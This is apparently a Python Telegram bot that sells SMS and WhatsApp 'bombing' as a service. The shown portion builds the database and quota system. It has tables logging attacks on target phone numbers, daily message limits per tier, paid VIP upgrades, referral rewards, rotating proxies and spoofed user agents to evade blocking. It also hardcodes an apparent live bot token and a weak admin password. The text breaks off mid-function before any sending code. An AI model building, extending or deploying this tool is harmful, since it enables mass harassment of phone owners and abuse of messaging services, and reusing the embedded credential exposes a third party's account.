import requests
import json
import random
import time
import threading
import sqlite3
import os
from datetime import datetime, timedelta
import telebot
from telebot import types
import urllib.parse
from dotenv import load_dotenv
import schedule
import pickle
import base64
load_dotenv()  # تحميل متغيرات البيئة من ملف .env

# إعدادات الألوان - يجب أن تكون في البداية
RESET_COLOR = "\033[0m"
YELLOW = "\033[1;33m"
GREEN = "\033[1;32m"
RED = "\033[1;31m"
CYAN = "\033[1;36m"
BLUE = "\033[1;34m"

# تهيئة البوت
TOKEN = "8240563173:AAGifhRrjISXNp5ArBONvTlGFmN5qq2Ym-c"
bot = telebot.TeleBot(TOKEN)

def clean_markdown_text(text):
    """تنظيف النص من مشاكل تنسيق Markdown"""
    if not text:
        return text
    
    # إصلاح المشاكل الشائعة في Markdown
    special_chars = ['_', '*', '`', '[', ']', '(', ')', '~', '>', '#', '+', '-', '=', '|', '{', '}', '.', '!']
    
    for char in special_chars:
        text = text.replace(char, f'\\{char}')
    
    return text

def safe_send_message(chat_id, text, parse_mode=None, reply_markup=None):
    """إرسال رسالة آمنة مع معالجة الأخطاء"""
    max_retries = 2
    
    for attempt in range(max_retries):
        try:
            if parse_mode == 'Markdown':
                # تنظيف النص من مشاكل Markdown في المحاولة الأولى فقط
                if attempt == 0:
                    text = clean_markdown_text(text)
                else:
                    parse_mode = None  # إلغاء التنسيق في المحاولات التالية
            
            bot.send_message(chat_id, text, parse_mode=parse_mode, reply_markup=reply_markup)
            return True
            
        except Exception as e:
            print(f"{RED}❌ محاولة {attempt + 1} فشلت: {e}{RESET_COLOR}")
            
            if attempt == max_retries - 1:
                # المحاولة الأخيرة: إرسال رسالة بديلة
                try:
                    if len(text) > 100:
                        short_text = text[:100] + "..."
                    else:
                        short_text = text
                    bot.send_message(chat_id, f"📨 {short_text}")
                    return True
                except:
                    return False
            else:
                # الانتظار قبل المحاولة التالية
                time.sleep(1)
    
    return False

# قناة الاشتراك الإجباري
CHANNEL_USERNAME = "@MsForextrading9"

# إعدادات النظام
PASSWORD = "123123"
ADMIN_IDS = [6096879850]  # ضع هنا ID الأدمن

# إعدادات المستويات
USER_LEVELS = {
    'normal': {
        'daily_sms_limit': 300,
        'daily_whatsapp_limit': 30,
        'per_number_hourly_limit': 25,
        'referral_bonus': 100,
        'upgrade_requirement': 'payment'  # 'payment' أو 'referrals'
    },
    'vip': {
        'daily_sms_limit': 900,
        'daily_whatsapp_limit': 90,
        'per_number_hourly_limit': 40,
        'referral_bonus': 200,
        'referrals_required': 30,
        'monthly_price': 2
    },
    'elite': {  # إضافة مستوى elite كنسخة من VIP
        'daily_sms_limit': 900,
        'daily_whatsapp_limit': 90,
        'per_number_hourly_limit': 40,
        'referral_bonus': 200,
        'referrals_required': 30,
        'monthly_price': 2
    }
}

# قوائم البروكسيات ووكلاء المستخدم
proxies = [
    {"http": "http://123.456.789.0:8080"},
    {"http": "http://98.765.432.1:3128"},
    {"http": "http://192.168.0.1:1080"},
    {'http': 'http://3.71.96.137:8090'},
    {'http': 'http://49.13.173.87:8081'},
    {'http': 'http://49.12.235.70:8081'},
    {'http': 'http://49.12.235.70:80'},
    {'http': 'http://49.13.173.87:80'},
    {'http': 'http://116.202.121.34:3128'},
    {"socks4": "socks4://148.72.215.230:55327"},
    {"socks4": "socks4://37.59.213.49:56887"},
    {"socks4": "socks4://200.46.30.210:4153"}
]

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.5735.134 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.5735.134 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 15_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/15.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.5735.134 Safari/537.36",
    "Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.5735.134 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.101 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.121 Safari/537.36",
    "Mozilla/5.0 (iPad; CPU OS 14_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 9; Mi A1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/75.0.3770.142 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 11; Win64; x64; rv:99.0) Gecko/20100101 Firefox/99.0",
    "Mozilla/5.0 (Linux; U; Android 8.1.0) AppleWebKit/534.30 (KHTML, like Gecko) Version/4.0 Safari/534.30"
]

# المتغيرات العالمية
user_sessions = {}
active_workers = {}
worker_performance = {}
current_master = None
BOT_STATUS = "running"
banned_users = set()
banned_numbers = set()

# قاعدة البيانات
class Database:
    def __init__(self):
        self.db_type = 'sqlite'  # افتراضي
        self.conn = None
        
        # محاولة الاتصال بـ PostgreSQL أولاً
        if self.connect_postgresql():
            print(f"{GREEN}✅ تم الاتصال بقاعدة PostgreSQL على Railway{RESET_COLOR}")
        else:
            # إذا فشل، استخدم SQLite
            self.setup_sqlite()
        
        self.create_tables()
        self.upgrade_database()
        self.repair_tables()
        self.load_banned_lists()
        self.fix_user_levels()
    
    def repair_tables(self):
        """إصلاح الجداول التالفة"""
        try:
            cursor = self.conn.cursor()
        
            # إصلاح جدول banned_numbers إذا كان تالفاً
            try:
                cursor.execute("SELECT number FROM banned_numbers LIMIT 1")
            except:
                print(f"{YELLOW}🔄 إصلاح جدول banned_numbers...{RESET_COLOR}")
                cursor.execute("DROP TABLE IF EXISTS banned_numbers")
                cursor.execute('''
                    CREATE TABLE banned_numbers (
                        id INTEGER PRIMARY KEY AUTOINCREMENT,
                        number TEXT UNIQUE,
                        banned_by INTEGER,
                        ban_reason TEXT,
                        ban_date TEXT
                    )
                ''')
        
            # إصلاح مستويات المستخدمين
            cursor.execute("UPDATE users SET user_level = 'normal' WHERE user_level NOT IN ('normal', 'vip') OR user_level IS NULL")
        
            self.conn.commit()
            print(f"{GREEN}✅ تم إصلاح الجداول بنجاح{RESET_COLOR}")
        except Exception as e:
            print(f"{RED}❌ خطأ في إصلاح الجداول: {e}{RESET_COLOR}")
    
    def fix_user_levels(self):
        """تصحيح مستويات المستخدمين غير المعروفة"""
        cursor = self.conn.cursor()
    
        try:
            # الحصول على جميع المستخدمين
            cursor.execute('SELECT user_id, user_level FROM users')
            all_users = cursor.fetchall()
        
            fixed_count = 0
            for user_id, user_level in all_users:
                if user_level not in ['normal', 'vip'] or user_level is None:
                    print(f"{YELLOW}🔄 تصحيح مستوى المستخدم {user_id} من '{user_level}' إلى 'normal'{RESET_COLOR}")
                    cursor.execute('UPDATE users SET user_level = ? WHERE user_id = ?', ('normal', user_id))
                    fixed_count += 1
        
            if fixed_count > 0:
                self.conn.commit()
                print(f"{GREEN}✅ تم تصحيح {fixed_count} مستخدم بمستويات غير معروفة{RESET_COLOR}")
        except Exception as e:
            print(f"{RED}❌ خطأ في تصحيح مستويات المستخدمين: {e}{RESET_COLOR}")
    
    def connect_postgresql(self):
        """محاولة الاتصال بـ PostgreSQL"""
        try:
            database_url = os.getenv('DATABASE_URL')
            if database_url and database_url.startswith('postgresql://'):
                import psycopg2
                self.conn = psycopg2.connect(database_url, sslmode='require')
                self.db_type = 'postgresql'
                return True
        except Exception as e:
            print(f"{YELLOW}⚠️  فشل الاتصال بـ PostgreSQL: {e}{RESET_COLOR}")
            print(f"{YELLOW}⚠️  سيتم استخدام SQLite محلياً{RESET_COLOR}")
        return False
    
    def setup_sqlite(self):
        """إعداد SQLite للتطوير المحلي"""
        os.makedirs('database', exist_ok=True)
        self.db_path = 'database/users.db'
        
        # التحقق إذا كان الملف موجوداً
        db_exists = os.path.exists(self.db_path)
        
        self.conn = sqlite3.connect(self.db_path, check_same_thread=False)
        self.db_type = 'sqlite'
        
        if not db_exists:
            print(f"{GREEN}✅ تم إنشاء قاعدة بيانات SQLite جديدة في: {self.db_path}{RESET_COLOR}")
        else:
            print(f"{GREEN}✅ تم تحميل قاعدة البيانات SQLite الموجودة من: {self.db_path}{RESET_COLOR}")
    
    def create_tables(self):
        """إنشاء الجداول إذا لم تكن موجودة"""
        cursor = self.conn.cursor()
        
        try:
            if self.db_type == 'postgresql':
                # استخدام PostgreSQL syntax
                self.create_tables_postgresql(cursor)
            else:
                # استخدام SQLite syntax
                self.create_tables_sqlite(cursor)
            
            self.conn.commit()
            print(f"{GREEN}✅ تم إنشاء/تحميل الجداول بنجاح{RESET_COLOR}")
            
        except Exception as e:
            print(f"{RED}❌ خطأ في إنشاء الجداول: {e}{RESET_COLOR}")
            self.conn.rollback()
    
    def create_tables_postgresql(self, cursor):
        """إنشاء الجداول لـ PostgreSQL"""
        # جدول المستخدمين
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS users (
                user_id BIGINT PRIMARY KEY,
                username TEXT,
                join_date TEXT,
                referral_code TEXT UNIQUE,
                referred_by BIGINT,
                daily_sms_used INTEGER DEFAULT 0,
                daily_whatsapp_used INTEGER DEFAULT 0,
                last_reset_date TEXT,
                total_referrals INTEGER DEFAULT 0,
                total_sms_sent INTEGER DEFAULT 0,
                total_whatsapp_sent INTEGER DEFAULT 0,
                is_admin BOOLEAN DEFAULT FALSE,
                user_level TEXT DEFAULT 'normal',
                vip_expiry_date TEXT,
                referrals_count INTEGER DEFAULT 0
            )
        ''')
        
        # جدول الدعوات
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS referrals (
                id SERIAL PRIMARY KEY,
                referrer_id BIGINT,
                referred_id BIGINT,
                join_date TEXT,
                bonus_claimed BOOLEAN DEFAULT FALSE
            )
        ''')
        
        # جدول MSC
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS msc_links (
                id SERIAL PRIMARY KEY,
                owner_id BIGINT,
                referral_code TEXT UNIQUE,
                gift_count INTEGER,
                max_users INTEGER,
                current_users INTEGER DEFAULT 0,
                created_date TEXT,
                is_active BOOLEAN DEFAULT TRUE
            )
        ''')
        
        # جدول الجلسات النشطة
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS active_sessions (
                user_id BIGINT PRIMARY KEY,
                session_data TEXT,
                last_activity TEXT
            )
        ''')
        
        # جدول MSC المستخدمة
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS msc_used_links (
                id SERIAL PRIMARY KEY,
                user_id BIGINT,
                msc_link TEXT,
                used_date TEXT,
                UNIQUE(user_id, msc_link)
            )
        ''')
        
        # جدول المهام
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS missions (
                id SERIAL PRIMARY KEY,
                mission_type TEXT,
                mission_target TEXT,
                reward_sms INTEGER DEFAULT 0,
                reward_whatsapp INTEGER DEFAULT 0,
                created_by BIGINT,
                created_date TEXT,
                is_active BOOLEAN DEFAULT TRUE
            )
        ''')
        
        # جدول المهام المكتملة
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS completed_missions (
                id SERIAL PRIMARY KEY,
                user_id BIGINT,
                mission_id INTEGER,
                completed_date TEXT,
                reward_claimed BOOLEAN DEFAULT FALSE,
                UNIQUE(user_id, mission_id)
            )
        ''')
        
        # جدول المحظورين
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS banned_users (
                user_id BIGINT PRIMARY KEY,
                banned_by BIGINT,
                ban_reason TEXT,
                ban_date TEXT
            )
        ''')
        
        # جدول الأرقام المحظورة
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS banned_numbers (
                id SERIAL PRIMARY KEY,
                number TEXT UNIQUE,
                banned_by BIGINT,
                ban_reason TEXT,
                ban_date TEXT
            )
        ''')
        
        # جدول هجمات SMS
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS sms_attacks (
                id SERIAL PRIMARY KEY,
                user_id BIGINT,
                target_number TEXT,
                sms_count INTEGER,
                success_count INTEGER,
                failure_count INTEGER,
                start_time TEXT,
                end_time TEXT,
                duration TEXT
            )
        ''')
        
        # جدول هجمات واتساب
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS whatsapp_attacks (
                id SERIAL PRIMARY KEY,
                user_id BIGINT,
                target_number TEXT,
                spam_count INTEGER,
                success_count INTEGER,
                failure_count INTEGER,
                start_time TEXT,
                end_time TEXT,
                duration TEXT
            )
        ''')
    
    def create_tables_sqlite(self, cursor):
        """إنشاء الجداول لـ SQLite (الكود الأصلي)"""
        # جدول المستخدمين
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS users (
                user_id INTEGER PRIMARY KEY,
                username TEXT,
                join_date TEXT,
                referral_code TEXT UNIQUE,
                referred_by INTEGER,
                daily_sms_used INTEGER DEFAULT 0,
                daily_whatsapp_used INTEGER DEFAULT 0,
                last_reset_date TEXT,
                total_referrals INTEGER DEFAULT 0,
                total_sms_sent INTEGER DEFAULT 0,
                total_whatsapp_sent INTEGER DEFAULT 0,
                is_admin BOOLEAN DEFAULT FALSE,
                user_level TEXT DEFAULT 'normal',
                vip_expiry_date TEXT,
                referrals_count INTEGER DEFAULT 0
            )
        ''')
        
        # جدول الدعوات
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS referrals (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                referrer_id INTEGER,
                referred_id INTEGER,
                join_date TEXT,
                bonus_claimed BOOLEAN DEFAULT FALSE
            )
        ''')
        
        # جدول MSC
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS msc_links (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                owner_id INTEGER,
                referral_code TEXT UNIQUE,
                gift_count INTEGER,
                max_users INTEGER,
                current_users INTEGER DEFAULT 0,
                created_date TEXT,
                is_active BOOLEAN DEFAULT TRUE
            )
        ''')
        
        # جدول الجلسات النشطة
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS active_sessions (
                user_id INTEGER PRIMARY KEY,
                session_data TEXT,
                last_activity TEXT
            )
        ''')
        
        # جدول MSC المستخدمة
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS msc_used_links (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                msc_link TEXT,
                used_date TEXT,
                UNIQUE(user_id, msc_link)
            )
        ''')
        
        # جدول المهام
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS missions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                mission_type TEXT,
                mission_target TEXT,
                reward_sms INTEGER DEFAULT 0,
                reward_whatsapp INTEGER DEFAULT 0,
                created_by INTEGER,
                created_date TEXT,
                is_active BOOLEAN DEFAULT TRUE
            )
        ''')
        
        # جدول المهام المكتملة
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS completed_missions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                mission_id INTEGER,
                completed_date TEXT,
                reward_claimed BOOLEAN DEFAULT FALSE,
                UNIQUE(user_id, mission_id)
            )
        ''')
        
        # جدول المحظورين
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS banned_users (
                user_id INTEGER PRIMARY KEY,
                banned_by INTEGER,
                ban_reason TEXT,
                ban_date TEXT
            )
        ''')
        
        # جدول الأرقام المحظورة
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS banned_numbers (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                number TEXT UNIQUE,
                banned_by INTEGER,
                ban_reason TEXT,
                ban_date TEXT
            )
        ''')
        
        # جدول هجمات SMS
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS sms_attacks (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                target_number TEXT,
                sms_count INTEGER,
                success_count INTEGER,
                failure_count INTEGER,
                start_time TEXT,
                end_time TEXT,
                duration TEXT
            )
        ''')
        
        # جدول هجمات واتساب
        cursor.execute('''
            CREATE TABLE IF NOT EXISTS whatsapp_attacks (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER,
                target_number TEXT,
                spam_count INTEGER,
                success_count INTEGER,
                failure_count INTEGER,
                start_time TEXT,
                end_time TEXT,
                duration TEXT
            )
        ''')
    
    def upgrade_database(self):
        """ترقية قاعدة البيانات إذا كانت قديمة"""
        cursor = self.conn.cursor()
        
        try:
            # التحقق من وجود الأعمدة الجديدة وإضافتها إذا لم تكن موجودة
            if self.db_type == 'sqlite':
                cursor.execute("PRAGMA table_info(users)")
                columns = [column[1] for column in cursor.fetchall()]
                
                new_columns = ['user_level', 'vip_expiry_date', 'referrals_count']
                for column in new_columns:
                    if column not in columns:
                        print(f"{YELLOW}🔄 ترقية قاعدة البيانات: إضافة عمود {column}...{RESET_COLOR}")
                        if column == 'user_level':
                            cursor.execute(f'ALTER TABLE users ADD COLUMN {column} TEXT DEFAULT "normal"')
                        elif column == 'referrals_count':
                            cursor.execute(f'ALTER TABLE users ADD COLUMN {column} INTEGER DEFAULT 0')
                        else:
                            cursor.execute(f'ALTER TABLE users ADD COLUMN {column} TEXT')
            
            self.conn.commit()
            print(f"{GREEN}✅ تم ترقية قاعدة البيانات بنجاح{RESET_COLOR}")
            
        except Exception as e:
            print(f"{RED}❌ خطأ في ترقية قاعدة البيانات: {e}{RESET_COLOR}")
            self.conn.rollback()
    
    def load_banned_lists(self):
        """تحميل قوائم المحظورين من قاعدة البيانات"""
        global banned_users, banned_numbers
        
        try:
            cursor = self.conn.cursor()
            
            # تحميل المستخدمين المحظورين
            try:
                cursor.execute('SELECT user_id FROM banned_users')
                banned_users = set(row[0] for row in cursor.fetchall())
            except Exception as e:
                print(f"{YELLOW}⚠️  خطأ في تحميل المستخدمين المحظورين: {e}{RESET_COLOR}")
                banned_users = set()
                # إنشاء الجدول إذا لم يكن موجوداً
                cursor.execute('''
                    CREATE TABLE IF NOT EXISTS banned_users (
                        user_id INTEGER PRIMARY KEY,
                        banned_by INTEGER,
                        ban_reason TEXT,
                        ban_date TEXT
                    )
                ''')
            
            # تحميل الأرقام المحظورة
            try:
                cursor.execute('SELECT number FROM banned_numbers')
                banned_numbers = set(row[0] for row in cursor.fetchall())
            except Exception as e:
                print(f"{YELLOW}⚠️  خطأ في تحميل الأرقام المحظورة: {e}{RESET_COLOR}")
                banned_numbers = set()
                # إنشاء الجدول إذا لم يكن موجوداً
                cursor.execute('''
                    CREATE TABLE IF NOT EXISTS banned_numbers (
                        id INTEGER PRIMARY KEY AUTOINCREMENT,
                        number TEXT UNIQUE,
                        banned_by INTEGER,
                        ban_reason TEXT,
                        ban_date TEXT
                    )
                ''')
            
            self.conn.commit()
            print(f"{GREEN}✅ تم تحميل {len(banned_users)} مستخدم محظور و {len(banned_numbers)} رقم محظور{RESET_COLOR}")
            
        except Exception as e:
            print(f"{RED}❌ خطأ عام في تحميل قوائم المحظورين: {e}{RESET_COLOR}")
            banned_users = set()
            banned_numbers = set()

    def add_user(self, user_id, username, referral_code=None, referred_by=None, is_admin=False):
        cursor = self.conn.cursor()
        today = datetime.now().strftime('%Y-%m-%d')
        
        # التحقق أولاً إذا كان المستخدم موجود بالفعل
        cursor.execute('SELECT * FROM users WHERE user_id = ?', (user_id,))
        existing_user = cursor.fetchone()
        
        if existing_user:
            # تحديث البيانات إذا كان المستخدم موجوداً
            cursor.execute('''
                UPDATE users 
                SET username = ?, referral_code = COALESCE(?, referral_code), is_admin = ?
                WHERE user_id = ?
            ''', (username, referral_code, is_admin, user_id))
        else:
            # إضافة مستخدم جديد
            cursor.execute('''
                INSERT INTO users 
                (user_id, username, join_date, referral_code, referred_by, last_reset_date, is_admin, user_level)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            ''', (user_id, username, today, referral_code, referred_by, today, is_admin, 'normal'))
        
        if referred_by:
            cursor.execute('''
                INSERT OR IGNORE INTO referrals (referrer_id, referred_id, join_date)
                VALUES (?, ?, ?)
            ''', (referred_by, user_id, today))
            
            cursor.execute('''
                UPDATE users SET total_referrals = total_referrals + 1, referrals_count = referrals_count + 1
                WHERE user_id = ?
            ''', (referred_by,))
            
            # منح مكافأة الدعوة بناء على مستوى المستخدم
            referrer_info = self.get_user(referred_by)
            if referrer_info:
                referrer_level = referrer_info[12] if len(referrer_info) > 12 else 'normal'
                bonus = USER_LEVELS[referrer_level]['referral_bonus']
                
                cursor.execute('''
                    UPDATE users SET daily_sms_used = daily_sms_used - ?
                    WHERE user_id = ?
                ''', (bonus, referred_by))
        
        self.conn.commit()
    
    def get_user(self, user_id):
        cursor = self.conn.cursor()
        cursor.execute('SELECT * FROM users WHERE user_id = ?', (user_id,))
        return cursor.fetchone()
    
    def get_user_level(self, user_id):
        """الحصول على مستوى المستخدم"""
        cursor = self.conn.cursor()
        cursor.execute('SELECT user_level, vip_expiry_date FROM users WHERE user_id = ?', (user_id,))
        result = cursor.fetchone()
        
        if result:
            level, expiry_date = result
            # التحقق إذا انتهت مدة VIP
            if level == 'vip' and expiry_date:
                if datetime.now() > datetime.strptime(expiry_date, '%Y-%m-%d'):
                    # ترقية المستخدم إلى عادي
                    cursor.execute('UPDATE users SET user_level = "normal", vip_expiry_date = NULL WHERE user_id = ?', (user_id,))
                    self.conn.commit()
                    return 'normal'
            return level
        return 'normal'
    
    def upgrade_to_vip(self, user_id, method='payment'):
        """ترقية المستخدم إلى VIP"""
        cursor = self.conn.cursor()
        
        if method == 'referrals':
            # التحقق من عدد الدعوات
            cursor.execute('SELECT referrals_count FROM users WHERE user_id = ?', (user_id,))
            result = cursor.fetchone()
            if result and result[0] >= USER_LEVELS['vip']['referrals_required']:
                # حساب تاريخ الانتهاء (شهر من الآن)
                expiry_date = (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d')
                cursor.execute('UPDATE users SET user_level = "vip", vip_expiry_date = ? WHERE user_id = ?', (expiry_date, user_id))
                self.conn.commit()
                return True
            return False
        else:
            # طريقة الدفع
            expiry_date = (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d')
            cursor.execute('UPDATE users SET user_level = "vip", vip_expiry_date = ? WHERE user_id = ?', (expiry_date, user_id))
            self.conn.commit()
            return True
    
    def is_admin(self, user_id):
        cursor = self.conn.cursor()
        cursor.execute('SELECT is_admin FROM users WHERE user_id = ?', (user_id,))
        result = cursor.fetchone()
        return result and result[0] == 1
    
    def update_usage(self, user_id, sms_count=0, whatsapp_count=0):
        cursor = self.conn.cursor()
        
        self.reset_daily_limits_if_needed(user_id)
        
        cursor.execute('''
            UPDATE users 
            SET daily_sms_used = daily_sms_used + ?,
                daily_whatsapp_used = daily_whatsapp_used + ?,
                total_sms_sent = total_sms_sent + ?,
                total_whatsapp_sent = total_whatsapp_sent + ?
            WHERE user_id = ?
        ''', (sms_count, whatsapp_count, sms_count, whatsapp_count, user_id))
        
        self.conn.commit()
    
    def reset_daily_limits_if_needed(self, user_id):
        cursor = self.conn.cursor()
        today = datetime.now().strftime('%Y-%m-%d')
        
        cursor.execute('SELECT last_reset_date FROM users WHERE user_id = ?', (user_id,))
        result = cursor.fetchone()
        
        if result and result[0] != today:
            cursor.execute('''
                UPDATE users 
                SET daily_sms_used = 0, 
                    daily_whatsapp_used = 0,
                    last_reset_date = ?
                WHERE user_id = ?
            ''', (today, user_id))
            self.conn.commit()
    
    def get_remaining_limits(self, user_id):
        self.reset_daily_limits_if_needed(user_id)
    
        cursor = self.conn.cursor()
        cursor.execute('''
            SELECT daily_sms_used, daily_whatsapp_used, user_level
            FROM users WHERE user_id = ?
        ''', (user_id,))
    
        result = cursor.fetchone()
        if result:
            sms_used, whatsapp_used, user_level = result
        
            # إذا كان المستوى غير معروف، استخدم المستوى العادي
            if user_level not in USER_LEVELS:
                print(f"{YELLOW}⚠️  مستوى غير معروف '{user_level}' للمستخدم {user_id}، سيتم استخدام المستوى العادي{RESET_COLOR}")
                user_level = 'normal'
                # تحديث مستوى المستخدم في قاعدة البيانات
                cursor.execute('UPDATE users SET user_level = ? WHERE user_id = ?', ('normal', user_id))
                self.conn.commit()
        
            level_settings = USER_LEVELS[user_level]
        
            return {
                'sms_remaining': max(0, level_settings['daily_sms_limit'] - sms_used),
                'whatsapp_remaining': max(0, level_settings['daily_whatsapp_limit'] - whatsapp_used),
                'sms_used': sms_used,
                'whatsapp_used': whatsapp_used,
                'user_level': user_level,
                'daily_sms_limit': level_settings['daily_sms_limit'],
                'daily_whatsapp_limit': level_settings['daily_whatsapp_limit'],
                'per_number_hourly_limit': level_settings['per_number_hourly_limit']
            }
        return {
            'sms_remaining': 0, 
            'whatsapp_remaining': 0, 
            'sms_used': 0, 
            'whatsapp_used': 0,
            'user_level': 'normal',
            'daily_sms_limit': USER_LEVELS['normal']['daily_sms_limit'],
            'daily_whatsapp_limit': USER_LEVELS['normal']['daily_whatsapp_limit'],
            'per_number_hourly_limit': USER_LEVELS['normal']['per_number_hourly_limit']
        }
    
    def get_referral_info(self, user_id):
        cursor = self.conn.cursor()
        
        cursor.execute('SELECT referral_code, total_referrals, referrals_count, user_level FROM users WHERE user_id = ?', (user_id,))
        user_info = cursor.fetchone()
        
        cursor.execute('''
            SELECT u.username, r.join_date 
            FROM referrals r 
            JOIN users u ON r.referred_id = u.user_id 
            WHERE r.referrer_id = ?
        ''', (user_id,))
        
        referrals = cursor.fetchall()
        
        return {
            'referral_code': user_info[0] if user_info else None,
            'total_referrals': user_info[1] if user_info else 0,
            'referrals_count': user_info[2] if user_info else 0,
            'user_level': user_info[3] if user_info else 'normal',
            'referrals_list': referrals
        }
    
    def save_active_session(self, user_id, session_data):
        cursor = self.conn.cursor()
        cursor.execute('''
            INSERT OR REPLACE INTO active_sessions 
            (user_id, session_data, last_activity) 
            VALUES (?, ?, ?)
        ''', (user_id, json.dumps(session_data), datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
        self.conn.commit()
    
    def get_active_session(self, user_id):
        cursor = self.conn.cursor()
        cursor.execute('SELECT session_data FROM active_sessions WHERE user_id = ?', (user_id,))
        result = cursor.fetchone()
        if result:
            return json.loads(result[0])
        return None
    
    def delete_active_session(self, user_id):
        cursor = self.conn.cursor()
        cursor.execute('DELETE FROM active_sessions WHERE user_id = ?', (user_id,))
        self.conn.commit()
    
    def cleanup_old_sessions(self):
        cursor = self.conn.cursor()
        yesterday = (datetime.now() - timedelta(hours=1)).strftime('%Y-%m-%d %H:%M:%S')
        cursor.execute('DELETE FROM active_sessions WHERE last_activity < ?', (yesterday,))
        self.conn.commit()
    
    def has_used_msc_link(self, user_id, msc_link):
        """التحقق إذا كان المستخدم استخدم رابط MSC من قبل"""
        cursor = self.conn.cursor()
        cursor.execute('SELECT id FROM msc_used_links WHERE user_id = ? AND msc_link = ?', (user_id, msc_link))
        return cursor.fetchone() is not None
    
    def mark_msc_link_used(self, user_id, msc_link):
        """تسجيل استخدام رابط MSC"""
        cursor = self.conn.cursor()
        try:
            cursor.execute('''
                INSERT INTO msc_used_links (user_id, msc_link, used_date)
                VALUES (?, ?, ?)
            ''', (user_id, msc_link, datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
            self.conn.commit()
            return True
        except sqlite3.IntegrityError:
            # المستخدم استخدم الرابط من قبل
            return False
    
    # دوال نظام المهام الجديدة
    def add_mission(self, mission_type, mission_target, reward_sms, reward_whatsapp, created_by):
        """إضافة مهمة جديدة"""
        cursor = self.conn.cursor()
        cursor.execute('''
            INSERT INTO missions (mission_type, mission_target, reward_sms, reward_whatsapp, created_by, created_date)
            VALUES (?, ?, ?, ?, ?, ?)
        ''', (mission_type, mission_target, reward_sms, reward_whatsapp, created_by, datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
        self.conn.commit()
        return cursor.lastrowid
    
    def get_active_missions(self):
        """الحصول على المهام النشطة"""
        cursor = self.conn.cursor()
        cursor.execute('''
            SELECT m.*, u.username 
            FROM missions m 
            LEFT JOIN users u ON m.created_by = u.user_id 
            WHERE m.is_active = TRUE
        ''')
        return cursor.fetchall()
    
    def get_mission(self, mission_id):
        """الحصول على مهمة محددة"""
        cursor = self.conn.cursor()
        cursor.execute('SELECT * FROM missions WHERE id = ?', (mission_id,))
        return cursor.fetchone()
    
    def delete_mission(self, mission_id):
        """حذف مهمة"""
        cursor = self.conn.cursor()
        cursor.execute('DELETE FROM missions WHERE id = ?', (mission_id,))
        self.conn.commit()
        return cursor.rowcount > 0
    
    def get_user_completed_missions(self, user_id):
        """الحصول على المهام المكتملة للمستخدم"""
        cursor = self.conn.cursor()
        cursor.execute('''
            SELECT m.*, cm.completed_date, cm.reward_claimed
            FROM completed_missions cm
            JOIN missions m ON cm.mission_id = m.id
            WHERE cm.user_id = ?
        ''', (user_id,))
        return cursor.fetchall()
    
    def complete_mission(self, user_id, mission_id):
        """إكمال مهمة"""
        cursor = self.conn.cursor()
        try:
            cursor.execute('''
                INSERT INTO completed_missions (user_id, mission_id, completed_date)
                VALUES (?, ?, ?)
            ''', (user_id, mission_id, datetime.now().strftime('%Y-%m-%d %H:%M:%S')))
            self.conn.commit()
            return True
        except sqlite3.IntegrityError:
            # المهمة مكتملة مسبقاً
            return False
    
    def claim_mission_reward(self, user_id, mission_id):
        """المطالبة بمكافأة المهمة"""
        cursor = self.conn.cursor()
        
        # التحقق إذا تمت المطالبة مسبقاً
        cursor.execute('SELECT reward_claimed FROM completed_missions WHERE user_id = ? AND mission_id = ?', (user_id, mission_id))
